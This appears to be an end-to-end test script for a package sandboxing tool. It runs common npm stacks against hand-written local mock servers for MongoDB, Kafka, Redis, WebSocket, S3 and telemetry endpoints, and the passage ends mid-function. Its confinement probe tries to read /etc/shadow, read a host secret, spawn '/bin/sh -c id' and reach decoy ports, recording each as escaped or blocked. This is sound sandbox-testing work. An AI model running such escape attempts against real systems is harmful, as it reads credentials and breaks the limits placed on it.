#!/usr/bin/env node
// Wave 5 Real-World Data, Messaging, Realtime, Cloud SDK, Observability & ORM Gauntlet
// Tests 12 major remaining high-download npm stacks end-to-end through:
//   tts-box add -> tts-box audit --offline -> tts-box install -> tts check -> tts-box serve
// Includes genuine local wire-protocol servers (MongoDB OP_MSG/BSON, RFC 6455 WebSocket,
// Redis RESP2+Lua for BullMQ, Kafka binary protocol, AWS S3 SigV4, OTLP HTTP, Sentry Envelope)
// plus 5-way confinement probes (FS, env, exec, decoy TCP, UDP) and cloud supply-chain attack sim.

import crypto from "node:crypto";
import { spawn, spawnSync } from "node:child_process";
import dgram from "node:dgram";
import fs from "node:fs";
import http from "node:http";
import net from "node:net";
import os from "node:os";
import path from "node:path";

const root = process.cwd();
let ttsBin = path.join(root, "target/release/tts");
let ttsBoxBin = path.join(root, "target/release/tts-box");
let onlySet = null;
let jsonOut = null;

for (const arg of process.argv.slice(2)) {
  if (arg.startsWith("--tts=")) ttsBin = path.resolve(arg.slice(6));
  else if (arg.startsWith("--tts-box=")) ttsBoxBin = path.resolve(arg.slice(10));
  else if (arg.startsWith("--only=")) onlySet = new Set(arg.slice(7).split(",").filter(Boolean));
  else if (arg.startsWith("--json=")) jsonOut = path.resolve(arg.slice(7));
  else {
    console.error(`unknown arg: ${arg}`);
    process.exit(2);
  }
}

function runSync(bin, args, opts = {}) {
  const t0 = performance.now();
  const r = spawnSync(bin, args, {
    encoding: "utf8",
    timeout: opts.timeoutMs ?? 240_000,
    env: { ...process.env, ...(opts.env ?? {}) },
    cwd: opts.cwd,
  });
  return {
    code: r.status,
    signal: r.signal,
    stdout: (r.stdout ?? "").trim(),
    stderr: (r.stderr ?? "").trim(),
    error: r.error ? String(r.error) : null,
    ms: Math.round(performance.now() - t0),
  };
}

function writeFiles(baseDir, map) {
  for (const [rel, content] of Object.entries(map)) {
    const p = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, content);
  }
}

function portOf(v) {
  return typeof v === "number" ? v : Number(String(v).split(":").pop());
}

async function waitListen(file, proc, stderrBuf, timeoutMs = 30_000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (proc.exitCode !== null) {
      throw new Error(`tts-box serve exited early (${proc.exitCode}): ${stderrBuf.join("").slice(0, 900)}`);
    }
    if (fs.existsSync(file)) {
      const txt = fs.readFileSync(file, "utf8").trim();
      if (txt) {
        try {
          return JSON.parse(txt);
        } catch {}
      }
    }
    await new Promise((r) => setTimeout(r, 40));
  }
  throw new Error(`timed out waiting for listen file (${stderrBuf.join("").slice(0, 700)})`);
}

function httpReq(port, method, urlPath, { headers = {}, body = null, timeoutMs = 25_000 } = {}) {
  return new Promise((resolve, reject) => {
    const t0 = performance.now();
    const hdrs = { ...headers };
    if (body !== null && hdrs["content-length"] === undefined) {
      hdrs["content-length"] = String(Buffer.isBuffer(body) ? body.length : Buffer.byteLength(body));
    }
    const req = http.request(
      { host: "127.0.0.1", port, method, path: urlPath, headers: hdrs, timeout: timeoutMs },
      (res) => {
        const chunks = [];
        res.on("data", (c) => chunks.push(c));
        res.on("end", () => {
          const buf = Buffer.concat(chunks);
          resolve({
            status: res.statusCode,
            headers: res.headers,
            buf,
            body: buf.toString("utf8"),
            ms: Math.round((performance.now() - t0) * 100) / 100,
          });
        });
      },
    );
    req.on("error", reject);
    req.on("timeout", () => req.destroy(new Error(`httpReq timeout ${method} ${urlPath}`)));
    if (body !== null) req.write(body);
    req.end();
  });
}

// ============================================================================
// Minimal BSON Codec + Mock MongoDB Wire Server (OP_MSG 2013 & OP_QUERY 2004)
// ============================================================================

function bsonEncode(obj) {
  const parts = [];
  for (const [k, v] of Object.entries(obj)) {
    if (v === undefined) continue;
    const keyBuf = Buffer.concat([Buffer.from(k, "utf8"), Buffer.from([0])]);
    if (typeof v === "string") {
      const s = Buffer.from(v, "utf8");
      const len = Buffer.alloc(4);
      len.writeInt32LE(s.length + 1, 0);
      parts.push(Buffer.from([0x02]), keyBuf, len, s, Buffer.from([0]));
    } else if (typeof v === "boolean") {
      parts.push(Buffer.from([0x08]), keyBuf, Buffer.from([v ? 1 : 0]));
    } else if (v === null) {
      parts.push(Buffer.from([0x0a]), keyBuf);
    } else if (typeof v === "number") {
      if (Number.isInteger(v) && v >= -2147483648 && v <= 2147483647) {
        const b = Buffer.alloc(4);
        b.writeInt32LE(v, 0);
        parts.push(Buffer.from([0x10]), keyBuf, b);
      } else {
        const b = Buffer.alloc(8);
        b.writeDoubleLE(v, 0);
        parts.push(Buffer.from([0x01]), keyBuf, b);
      }
    } else if (v instanceof Date) {
      const b = Buffer.alloc(8);
      b.writeBigInt64LE(BigInt(v.getTime()), 0);
      parts.push(Buffer.from([0x09]), keyBuf, b);
    } else if (v && typeof v === "object" && v.__bsonOid instanceof Buffer) {
      parts.push(Buffer.from([0x07]), keyBuf, v.__bsonOid);
    } else if (v && typeof v === "object" && typeof v.__bsonLong === "bigint") {
      const b = Buffer.alloc(8);
      b.writeBigInt64LE(v.__bsonLong, 0);
      parts.push(Buffer.from([0x12]), keyBuf, b);
    } else if (Array.isArray(v)) {
      const arrObj = {};
      v.forEach((item, idx) => (arrObj[String(idx)] = item));
      parts.push(Buffer.from([0x04]), keyBuf, bsonEncode(arrObj));
    } else if (typeof v === "object") {
      parts.push(Buffer.from([0x03]), keyBuf, bsonEncode(v));
    }
  }
  const body = Buffer.concat(parts);
  const out = Buffer.alloc(4 + body.length + 1);
  out.writeInt32LE(out.length, 0);
  body.copy(out, 4);
  out[out.length - 1] = 0;
  return out;
}

function bsonDecode(buf, offset = 0) {
  const size = buf.readInt32LE(offset);
  const end = offset + size - 1;
  let pos = offset + 4;
  const out = {};
  while (pos < end) {
    const type = buf[pos++];
    const nul = buf.indexOf(0, pos);
    const key = buf.subarray(pos, nul).toString("utf8");
    pos = nul + 1;
    if (type === 0x01) {
      out[key] = buf.readDoubleLE(pos);
      pos += 8;
    } else if (type === 0x02) {
      const slen = buf.readInt32LE(pos);
      pos += 4;
      out[key] = buf.subarray(pos, pos + slen - 1).toString("utf8");
      pos += slen;
    } else if (type === 0x03 || type === 0x04) {
      const subLen = buf.readInt32LE(pos);
      const sub = bsonDecode(buf, pos);
      out[key] = type === 0x04 ? Object.values(sub) : sub;
      pos += subLen;
    } else if (type === 0x05) {
      const blen = buf.readInt32LE(pos);
      pos += 5 + blen;
      out[key] = "<bin>";
    } else if (type === 0x07) {
      out[key] = { __bsonOid: Buffer.from(buf.subarray(pos, pos + 12)) };
      pos += 12;
    } else if (type === 0x08) {
      out[key] = buf[pos++] !== 0;
    } else if (type === 0x09) {
      out[key] = new Date(Number(buf.readBigInt64LE(pos)));
      pos += 8;
    } else if (type === 0x0a) {
      out[key] = null;
    } else if (type === 0x10) {
      out[key] = buf.readInt32LE(pos);
      pos += 4;
    } else if (type === 0x11 || type === 0x12) {
      out[key] = { __bsonLong: buf.readBigInt64LE(pos) };
      pos += 8;
    } else {
      break;
    }
  }
  return out;
}

function startMockMongo() {
  return new Promise((resolve) => {
    const collections = new Map();
    const ops = [];
    let nextReqId = 100;
    const srv = net.createServer((sock) => {
      sock.on("error", () => {});
      let buf = Buffer.alloc(0);
      sock.on("data", (chunk) => {
        buf = Buffer.concat([buf, chunk]);
        while (buf.length >= 16) {
          const msgLen = buf.readInt32LE(0);
          if (buf.length < msgLen) break;
          const frame = buf.subarray(0, msgLen);
          buf = buf.subarray(msgLen);
          const reqId = frame.readInt32LE(4);
          const opCode = frame.readInt32LE(12);

          let cmdDoc = {};
          let extraDocs = [];
          if (opCode === 2004) {
            // OP_QUERY: flags(4) + fullCollectionName(cstring) + skip(4) + return(4) + query(bson)
            const nul = frame.indexOf(0, 20);
            cmdDoc = bsonDecode(frame, nul + 1 + 8);
          } else if (opCode === 2013) {
            // OP_MSG: flagBits(4) + sections...
            let pos = 20;
            while (pos < frame.length) {
              const kind = frame[pos++];
              if (kind === 0) {
                const len = frame.readInt32LE(pos);
                cmdDoc = bsonDecode(frame, pos);
                pos += len;
              } else if (kind === 1) {
                const secSize = frame.readInt32LE(pos);
                const secEnd = pos + secSize;
                const idNul = frame.indexOf(0, pos + 4);
                let dpos = idNul + 1;
                while (dpos < secEnd) {
                  const dlen = frame.readInt32LE(dpos);
                  extraDocs.push(bsonDecode(frame, dpos));
                  dpos += dlen;
                }
                pos = secEnd;
              } else {
                break;
              }
            }
          }

          let reply = { ok: 1 };
          if (cmdDoc.hello || cmdDoc.ismaster || cmdDoc.isMaster) {
            ops.push("hello");
            reply = {
              isWritablePrimary: true,
              ismaster: true,
              helloOk: true,
              maxBsonObjectSize: 16777216,
              maxMessageSizeBytes: 48000000,
              maxWriteBatchSize: 100000,
              localTime: new Date(),
              logicalSessionTimeoutMinutes: 30,
              minWireVersion: 0,
              maxWireVersion: 21,
              readOnly: false,
              ok: 1,
            };
          } else if (cmdDoc.ping) {
            ops.push("ping");
            reply = { ok: 1 };
          } else if (cmdDoc.insert) {
            const coll = String(cmdDoc.insert);
            ops.push(`insert:${coll}`);
            const list = collections.get(coll) ?? [];
            const docs = Array.isArray(cmdDoc.documents) ? cmdDoc.documents : extraDocs;
            for (const d of docs) list.push(d);
            collections.set(coll, list);
            reply = { n: docs.length, ok: 1 };
          } else if (cmdDoc.find) {
            const coll = String(cmdDoc.find);
            ops.push(`find:${coll}`);
            const list = collections.get(coll) ?? [];
            reply = {
              cursor: {
                firstBatch: list,
                id: { __bsonLong: 0n },
                ns: `${cmdDoc.$db || "test"}.${coll}`,
              },
              ok: 1,
            };
          } else if (cmdDoc.createIndexes || cmdDoc.endSessions || cmdDoc.saslStart) {
            reply = { ok: 1 };
          }

          const repBson = bsonEncode(reply);
          if (opCode === 2004) {
            // OP_REPLY (opcode 1)
            const out = Buffer.alloc(16 + 20 + repBson.length);
            out.writeInt32LE(out.length, 0);
            out.writeInt32LE(++nextReqId, 4);
            out.writeInt32LE(reqId, 8);
            out.writeInt32LE(1, 12);
            out.writeInt32LE(0, 16); // responseFlags
            out.writeBigInt64LE(0n, 20); // cursorID
            out.writeInt32LE(0, 28); // startingFrom
            out.writeInt32LE(1, 32); // numberReturned
            repBson.copy(out, 36);
            sock.write(out);
          } else {
            // OP_MSG (opcode 2013)
            const out = Buffer.alloc(16 + 4 + 1 + repBson.length);
            out.writeInt32LE(out.length, 0);
            out.writeInt32LE(++nextReqId, 4);
            out.writeInt32LE(reqId, 8);
            out.writeInt32LE(2013, 12);
            out.writeUInt32LE(0, 16); // flagBits
            out[20] = 0; // section kind 0
            repBson.copy(out, 21);
            sock.write(out);
          }
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, ops, collections, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

// ============================================================================
// Mock RFC 6455 WebSocket Server (for `ws` client inside sandbox)
// ============================================================================

function wsSendText(sock, text) {
  const payload = Buffer.from(text, "utf8");
  let hdr;
  if (payload.length < 126) {
    hdr = Buffer.from([0x81, payload.length]);
  } else {
    hdr = Buffer.alloc(4);
    hdr[0] = 0x81;
    hdr[1] = 126;
    hdr.writeUInt16BE(payload.length, 2);
  }
  sock.write(Buffer.concat([hdr, payload]));
}

function startMockWebSocket() {
  return new Promise((resolve) => {
    const received = [];
    const srv = http.createServer((_req, res) => {
      res.writeHead(426);
      res.end("Upgrade Required");
    });
    srv.on("upgrade", (req, sock) => {
      sock.on("error", () => {});
      const key = req.headers["sec-websocket-key"];
      const accept = crypto
        .createHash("sha1")
        .update(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11")
        .digest("base64");
      sock.write(
        "HTTP/1.1 101 Switching Protocols\r\n" +
          "Upgrade: websocket\r\n" +
          "Connection: Upgrade\r\n" +
          `Sec-WebSocket-Accept: ${accept}\r\n\r\n`,
      );
      let buf = Buffer.alloc(0);
      sock.on("data", (chunk) => {
        buf = Buffer.concat([buf, chunk]);
        while (buf.length >= 2) {
          const opcode = buf[0] & 0x0f;
          const masked = (buf[1] & 0x80) !== 0;
          let len = buf[1] & 0x7f;
          let off = 2;
          if (len === 126) {
            if (buf.length < 4) return;
            len = buf.readUInt16BE(2);
            off = 4;
          }
          const need = off + (masked ? 4 : 0) + len;
          if (buf.length < need) return;
          let payload = Buffer.from(buf.subarray(off + (masked ? 4 : 0), need));
          if (masked) {
            const mask = buf.subarray(off, off + 4);
            for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i % 4];
          }
          buf = buf.subarray(need);
          if (opcode === 0x8) {
            sock.write(Buffer.from([0x88, 0x00]));
            sock.end();
            return;
          }
          if (opcode === 0x1) {
            const msg = payload.toString("utf8");
            received.push(msg);
            wsSendText(sock, `echo:${msg}`);
          }
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, received, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

// ============================================================================
// Mock Redis RESP2 Server with Lua SCRIPT LOAD / EVALSHA (for BullMQ)
// ============================================================================

function respBulk(s) {
  if (s === null || s === undefined) return Buffer.from("$-1\r\n");
  const b = Buffer.from(String(s), "utf8");
  return Buffer.concat([Buffer.from(`$${b.length}\r\n`), b, Buffer.from("\r\n")]);
}

function parseRespArray(buf) {
  if (buf.length < 4 || buf[0] !== 0x2a) return null;
  const crlf0 = buf.indexOf("\r\n");
  if (crlf0 < 0) return null;
  const argc = Number(buf.subarray(1, crlf0).toString("utf8"));
  let pos = crlf0 + 2;
  const args = [];
  for (let i = 0; i < argc; i++) {
    if (pos >= buf.length || buf[pos] !== 0x24) return null;
    const lenEnd = buf.indexOf("\r\n", pos);
    if (lenEnd < 0) return null;
    const len = Number(buf.subarray(pos + 1, lenEnd).toString("utf8"));
    pos = lenEnd + 2;
    if (buf.length < pos + len + 2) return null;
    args.push(buf.subarray(pos, pos + len).toString("utf8"));
    pos += len + 2;
  }
  return { args, consumed: pos };
}

function startMockBullRedis() {
  return new Promise((resolve) => {
    const scripts = new Map();
    const jobs = [];
    let nextJobId = 0;
    const srv = net.createServer((sock) => {
      sock.on("error", () => {});
      let buf = Buffer.alloc(0);
      sock.on("data", (chunk) => {
        buf = Buffer.concat([buf, chunk]);
        while (true) {
          const parsed = parseRespArray(buf);
          if (!parsed) break;
          buf = buf.subarray(parsed.consumed);
          const args = parsed.args;
          const cmd = (args[0] ?? "").toUpperCase();
          if (cmd === "PING") {
            sock.write("+PONG\r\n");
          } else if (cmd === "INFO") {
            sock.write(respBulk("# Server\r\nredis_version:7.2.4\r\n# Memory\r\nmaxmemory_policy:noeviction\r\n"));
          } else if (cmd === "CLIENT" || cmd === "SELECT" || cmd === "QUIT") {
            sock.write("+OK\r\n");
            if (cmd === "QUIT") sock.end();
          } else if (cmd === "SCRIPT" && (args[1] ?? "").toUpperCase() === "LOAD") {
            const sha = crypto.createHash("sha1").update(args[2] ?? "").digest("hex");
            scripts.set(sha, args[2] ?? "");
            sock.write(respBulk(sha));
          } else if (cmd === "EVALSHA" || cmd === "EVAL") {
            const scriptSrc = cmd === "EVALSHA" ? (scripts.get(args[1]) ?? "") : (args[1] ?? "");
            const numKeys = Number(args[2] ?? 0);
            const evalArgs = args.slice(3 + numKeys);
            if (scriptSrc.includes("addStandardJob") || scriptSrc.includes("addJob") || evalArgs.length >= 2) {
              const id = String(++nextJobId);
              jobs.push({ id, keys: args.slice(3, 3 + numKeys), args: evalArgs.slice(0, 4) });
              sock.write(respBulk(id));
            } else {
              sock.write(respBulk("0"));
            }
          } else if (cmd === "HGETALL") {
            sock.write("*0\r\n");
          } else if (cmd === "LLEN" || cmd === "ZCARD" || cmd === "SCARD") {
            sock.write(`:${jobs.length}\r\n`);
          } else {
            sock.write("+OK\r\n");
          }
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, jobs, scripts, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

// ============================================================================
// Mock Kafka Binary Broker (ApiVersions=18, Metadata=3, Produce=0)
// ============================================================================

function kInt16(n) { const b = Buffer.alloc(2); b.writeInt16BE(n, 0); return b; }
function kInt32(n) { const b = Buffer.alloc(4); b.writeInt32BE(n, 0); return b; }
function kInt64(n) { const b = Buffer.alloc(8); b.writeBigInt64BE(BigInt(n), 0); return b; }
function kStr(s) {
  if (s === null) return kInt16(-1);
  const b = Buffer.from(s, "utf8");
  return Buffer.concat([kInt16(b.length), b]);
}
function kFrame(corrId, payload) {
  const body = Buffer.concat([kInt32(corrId), payload]);
  return Buffer.concat([kInt32(body.length), body]);
}

function startMockKafka() {
  return new Promise((resolve) => {
    const produced = [];
    let brokerPort = 0;
    const srv = net.createServer((sock) => {
      sock.on("error", () => {});
      let buf = Buffer.alloc(0);
      sock.on("data", (chunk) => {
        buf = Buffer.concat([buf, chunk]);
        while (buf.length >= 4) {
          const size = buf.readInt32BE(0);
          if (buf.length < 4 + size) break;
          const req = buf.subarray(4, 4 + size);
          buf = buf.subarray(4 + size);
          const apiKey = req.readInt16BE(0);
          const apiVer = req.readInt16BE(2);
          const corrId = req.readInt32BE(4);

          if (apiKey === 18) {
            // ApiVersionsResponse v0: error_code(2) + array[api_key(2), min_ver(2), max_ver(2)]
            // Restrict Metadata to v1 and Produce to v2 (well-supported by kafkajs without flexible headers!)
            const apis = [
              [0, 0, 2],   // Produce v0..2
              [3, 0, 1],   // Metadata v0..1
              [18, 0, 0],  // ApiVersions v0
            ];
            const payload = Buffer.concat([
              kInt16(0),
              kInt32(apis.length),
              ...apis.map(([k, mn, mx]) => Buffer.concat([kInt16(k), kInt16(mn), kInt16(mx)])),
            ]);
            sock.write(kFrame(corrId, payload));
          } else if (apiKey === 3) {
            // MetadataResponse v1: brokers[] + controller_id(4) + topics[]
            // Parse client_id + requested topic name
            const cidLen = req.readInt16BE(8);
            let pos = 10 + (cidLen > 0 ? cidLen : 0);
            const topicCount = req.readInt32BE(pos);
            pos += 4;
            const topics = [];
            for (let i = 0; i < Math.max(0, topicCount); i++) {
              const tlen = req.readInt16BE(pos);
              pos += 2;
              topics.push(req.subarray(pos, pos + tlen).toString("utf8"));
              pos += tlen;
            }
            const tList = topics.length ? topics : ["orders"];
            const broker = Buffer.concat([kInt32(1), kStr("127.0.0.1"), kInt32(brokerPort), kStr(null)]);
            const topicBufs = tList.map((t) =>
              Buffer.concat([
                kInt16(0), // error_code
                kStr(t),
                Buffer.from([0]), // is_internal (v1)
                kInt32(1), // 1 partition
                kInt16(0), // part error
                kInt32(0), // partition_id = 0
                kInt32(1), // leader = broker 1
                kInt32(1), kInt32(1), // replicas = [1]
                kInt32(1), kInt32(1), // isr = [1]
              ]),
            );
            const payload = Buffer.concat([
              kInt32(1), broker,
              kInt32(1), // controller_id (v1)
              kInt32(topicBufs.length), ...topicBufs,
            ]);
            sock.write(kFrame(corrId, payload));
          } else if (apiKey === 0) {
            // ProduceRequest v0..v2: client_id + acks(2) + timeout(4) + topics[name, partitions[id, msgset]]
            const cidLen = req.readInt16BE(8);
            let pos = 10 + (cidLen > 0 ? cidLen : 0);
            pos += 2 + 4; // acks + timeout
            const tc = req.readInt32BE(pos);
            pos += 4;
            const respTopics = [];
            for (let i = 0; i < tc; i++) {
              const tlen = req.readInt16BE(pos);
              pos += 2;
              const tname = req.subarray(pos, pos + tlen).toString("utf8");
              pos += tlen;
              const pc = req.readInt32BE(pos);
              pos += 4;
              const partResp = [];
              for (let j = 0; j < pc; j++) {
                const pid = req.readInt32BE(pos);
                pos += 4;
                const mlen = req.readInt32BE(pos);
                pos += 4;
                const rawBytes = req.subarray(pos, pos + mlen);
                pos += mlen;
                produced.push({ topic: tname, partition: pid, bytes: rawBytes.length, ascii: rawBytes.toString("latin1") });
                partResp.push(
                  apiVer >= 2
                    ? Buffer.concat([kInt32(pid), kInt16(0), kInt64(produced.length - 1), kInt64(-1)])
                    : Buffer.concat([kInt32(pid), kInt16(0), kInt64(produced.length - 1)]),
                );
              }
              respTopics.push(Buffer.concat([kStr(tname), kInt32(partResp.length), ...partResp]));
            }
            const throttle = apiVer >= 1 ? kInt32(0) : Buffer.alloc(0);
            sock.write(kFrame(corrId, Buffer.concat([kInt32(respTopics.length), ...respTopics, throttle])));
          }
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      brokerPort = srv.address().port;
      resolve({ port: brokerPort, produced, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

// ============================================================================
// Mock HTTP Servers (AWS S3 SigV4, OTLP Traces, Sentry Envelope, Echo, Decoys)
// ============================================================================

function startMockS3() {
  return new Promise((resolve) => {
    const objects = new Map();
    const authHeaders = [];
    const srv = http.createServer((req, res) => {
      const chunks = [];
      req.on("data", (c) => chunks.push(c));
      req.on("end", () => {
        const body = Buffer.concat(chunks);
        if (req.headers.authorization) authHeaders.push(req.headers.authorization);
        const key = (req.url || "/").split("?")[0];
        if (req.method === "PUT") {
          objects.set(key, body);
          const etag = `"${crypto.createHash("md5").update(body).digest("hex")}"`;
          res.writeHead(200, { etag, "content-length": "0" });
          res.end();
        } else if (req.method === "GET") {
          const obj = objects.get(key);
          if (!obj) {
            res.writeHead(404, { "content-type": "application/xml" });
            res.end("<Error><Code>NoSuchKey</Code></Error>");
          } else {
            res.writeHead(200, { "content-type": "application/octet-stream", "content-length": String(obj.length) });
            res.end(obj);
          }
        } else {
          res.writeHead(200);
          res.end();
        }
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, objects, authHeaders, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

function startMockIngest() {
  return new Promise((resolve) => {
    const requests = [];
    const srv = http.createServer((req, res) => {
      const chunks = [];
      req.on("data", (c) => chunks.push(c));
      req.on("end", () => {
        const buf = Buffer.concat(chunks);
        requests.push({
          method: req.method,
          url: req.url,
          contentType: req.headers["content-type"] || "",
          body: buf.toString("utf8"),
          bytes: buf.length,
        });
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ ok: true, method: req.method, path: req.url, receivedBytes: buf.length, echoed: buf.toString("utf8") }));
      });
    });
    srv.listen(0, "127.0.0.1", () => {
      resolve({ port: srv.address().port, requests, close: () => new Promise((r) => srv.close(r)) });
    });
  });
}

function startDecoys() {
  return new Promise((resolve) => {
    const tcp = net.createServer((s) => { s.on("error", () => {}); s.end("SECRET_DECOY"); });
    const udp = dgram.createSocket("udp4");
    tcp.listen(0, "127.0.0.1", () => {
      udp.bind(0, "127.0.0.1", () => {
        resolve({
          tcpPort: tcp.address().port,
          udpPort: udp.address().port,
          close: async () => {
            await new Promise((r) => tcp.close(r));
            await new Promise((r) => udp.close(r));
          },
        });
      });
    });
  });
}

// ============================================================================
// Shared Confinement Probes, Policy, and Runner
// ============================================================================

const CONFINEMENT_HELPER = `
import { readFileSync as __readFileSync } from "node:fs";
import { createConnection as __createConnection } from "node:net";
import { createSocket as __createUdpSocket } from "node:dgram";
import { execFileSync as __execFileSync } from "node:child_process";

export async function __probeEscape() {
  const results = {};
  try {
    __readFileSync("/etc/shadow", "utf8");
    results.shadow = "ESCAPED";
  } catch (e) {
    results.shadow = "blocked:" + (e?.code || "err");
  }
  results.secretEnv = process.env.GAUNTLET_HOST_SECRET ? "ESCAPED" : "blocked:absent";
  try {
    __execFileSync("/bin/sh", ["-c", "id"], { timeout: 1000 });
    results.childProc = "ESCAPED";
  } catch (e) {
    results.childProc = "blocked:" + (e?.code || "err");
  }
  const decoyTcp = Number(process.env.GAUNTLET_DECOY_TCP || "9");
  results.decoyTcp = await new Promise((resolve) => {
    try {
      const s = __createConnection({ host: "127.0.0.1", port: decoyTcp, timeout: 400 });
      s.on("connect", () => { s.destroy(); resolve("ESCAPED"); });
      s.on("error", (e) => resolve("blocked:" + (e?.code || "err")));
      s.on("timeout", () => { s.destroy(); resolve("blocked:timeout"); });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  results.udp = await new Promise((resolve) => {
    try {
      const u = __createUdpSocket("udp4");
      u.on("error", (e) => { try { u.close(); } catch {} resolve("blocked:" + (e?.code || "err")); });
      u.send(Buffer.from("hi"), Number(process.env.GAUNTLET_DECOY_UDP || "9"), "127.0.0.1", (e) => {
        try { u.close(); } catch {}
        resolve(e ? "blocked:" + (e?.code || "err") : "ESCAPED");
      });
    } catch (e) {
      resolve("blocked:" + (e?.code || "err"));
    }
  });
  const ok = !Object.values(results).includes("ESCAPED");
  return {
    status: 200,
    headers: [["content-type", "application/json"]],
    body: JSON.stringify({ ok, results }),
  };
}
`;

const BRIDGE_POLICY = `
interface State { readonly n: number; }
interface BoxReq {
  readonly method: string;
  readonly path: string;
  readonly headers: [string, string][];
  readonly body?: string;
}
interface BoxResp {
  readonly status: number;
  readonly headers?: [string, string][];
  readonly body?: string;
  readonly bodyBase64?: string;
}
type BoxAns = { readonly ok: BoxResp } | { readonly error: string };
interface HttpIn {
  readonly from: "listen";
  readonly listener: string;
  readonly method: string;
  readonly path: string;
  readonly headers: [string, string][];
  readonly body: string;
}
type Reply =
  | { readonly status: number; readonly headers?: [string, string][]; readonly body: string }
  | { readonly status: number; readonly headers?: [string, string][]; readonly bodyBase64: string };
interface Caps {
  ask(box: "app", fn: "handleHttp" | "__probeEscape", args: BoxReq[]): Promise<BoxAns>;
}
export const start: State = { n: 0 };
export async function handle(s: State, msg: HttpIn, caps: Caps): Promise<[State, { readonly reply: Reply }]> {
  const next: State = { n: s.n + 1 };
  if (msg.path === "/__probe") {
    const p = await caps.ask("app", "__probeEscape", []);
    if ("error" in p) return [next, { reply: { status: 502, body: p.error } }];
    return [next, { reply: { status: p.ok.status, headers: p.ok.headers ?? [], body: p.ok.body ?? "" } }];
  }
  const a = await caps.ask("app", "handleHttp", [{ method: msg.method, path: msg.path, headers: msg.headers, body: msg.body }]);
  if ("error" in a) return [next, { reply: { status: 502, body: a.error } }];
  if (a.ok.bodyBase64 !== undefined) {
    return [next, { reply: { status: a.ok.status, headers: a.ok.headers ?? [], bodyBase64: a.ok.bodyBase64 } }];
  }
  return [next, { reply: { status: a.ok.status, headers: a.ok.headers ?? [], body: a.ok.body ?? "" } }];
}
`;

async function runBoxTarget(cfg, decoys) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `tts-gw5-${cfg.id}-`));
  let proc = null;
  try {
    const boxSrc = path.join(dir, "box-src");
    const boxInst = path.join(dir, "box-inst");
    fs.mkdirSync(boxSrc, { recursive: true });

    let extraGrant = {};
    let extraEnv = {};
    let appFiles = cfg.appFiles ?? {};
    let pkgs = cfg.pkgs;
    let adapterCode = cfg.adapter;

    if (cfg.prepare) {
      const prep = await cfg.prepare(dir, boxSrc);
      if (prep?.extraGrant) extraGrant = prep.extraGrant;
      if (prep?.extraEnv) extraEnv = prep.extraEnv;
      if (prep?.appFiles) appFiles = { ...appFiles, ...prep.appFiles };
      if (prep?.pkgs) pkgs = prep.pkgs;
      if (prep?.adapter) adapterCode = prep.adapter;
    }

    if (Object.keys(appFiles).length > 0) {
      writeFiles(path.join(boxSrc, "app"), appFiles);
    }

    const adapterTmp = path.join(dir, "adapter.mjs");
    fs.writeFileSync(adapterTmp, `${CONFINEMENT_HELPER}\n${adapterCode}\n`);

    const addArgs = ["add", boxSrc, ...pkgs, `--adapter=${adapterTmp}`];
    if (cfg.beforeZero) addArgs.push("--before=0");
    const add = runSync(ttsBoxBin, addArgs, { timeoutMs: 240_000 });
    if (add.code !== 0) {
      throw new Error(`tts-box add failed (${add.code}): ${(add.stderr || add.stdout).slice(0, 700)}`);
    }
    const stamp = add.stdout.trim();
    const lockJson = JSON.parse(fs.readFileSync(path.join(boxSrc, "package-lock.json"), "utf8"));
    const depCount = Math.max(0, Object.keys(lockJson.packages ?? {}).length - 1);

    const aud = runSync(ttsBoxBin, ["audit", "--offline", boxSrc]);
    if (aud.code !== 0) {
      throw new Error(`tts-box audit --offline failed (${aud.code}): ${(aud.stderr || aud.stdout).slice(0, 500)}`);
    }

    const inst = runSync(ttsBoxBin, ["install", boxSrc, boxInst], { timeoutMs: 240_000 });
    if (inst.code !== 0) {
      throw new Error(`tts-box install failed (${inst.code}): ${(inst.stderr || inst.stdout).slice(0, 700)}`);
    }

    const policyPath = path.join(dir, "policy.ts");
    fs.writeFileSync(policyPath, BRIDGE_POLICY);
    const chk = runSync(ttsBin, ["check", policyPath]);
    if (chk.code !== 0) throw new Error(`tts check failed: ${chk.stderr || chk.stdout}`);

    const dataDir = path.join(dir, "data");
    if (cfg.needsWrite) fs.mkdirSync(dataDir, { recursive: true });

    const grant = {
      read: [...(cfg.read ?? []), ...(extraGrant.read ?? [])],
      write: [...(cfg.needsWrite ? [dataDir] : []), ...(extraGrant.write ?? [])],
      env: ["GAUNTLET_DECOY_TCP", "GAUNTLET_DECOY_UDP", ...(cfg.envKeys ?? []), ...(extraGrant.env ?? [])],
      net: cfg.net ?? false,
      ...(cfg.connectTcp?.length ? { connectTcp: cfg.connectTcp } : {}),
    };

    const manifestPath = path.join(dir, "manifest.json");
    fs.writeFileSync(
      manifestPath,
      JSON.stringify(
        {
          processes: [{ name: "edge", program: "policy.ts", boxes: ["app"] }],
          boxes: [{ name: "app", folder: "box-inst", lockfile: stamp, grant }],
          listen: [{ name: "http", bind: "127.0.0.1:0", mode: "http", to: "edge" }],
          limits: { deadline: 25_000, ...(cfg.limits ?? {}) },
        },
        null,
        2,
      ),
    );

    const listenFile = path.join(dir, "listen.json");
    const stderr = [];
    proc = spawn(ttsBoxBin, ["serve", manifestPath], {
      env: {
        ...process.env,
        TTS_BOX_LISTEN_FILE: listenFile,
        TTS_BOX_LOG_STDERR: "1",
        GAUNTLET_HOST_SECRET: "super-secret-host-token-never-visible",
        GAUNTLET_DECOY_TCP: String(decoys.tcpPort),
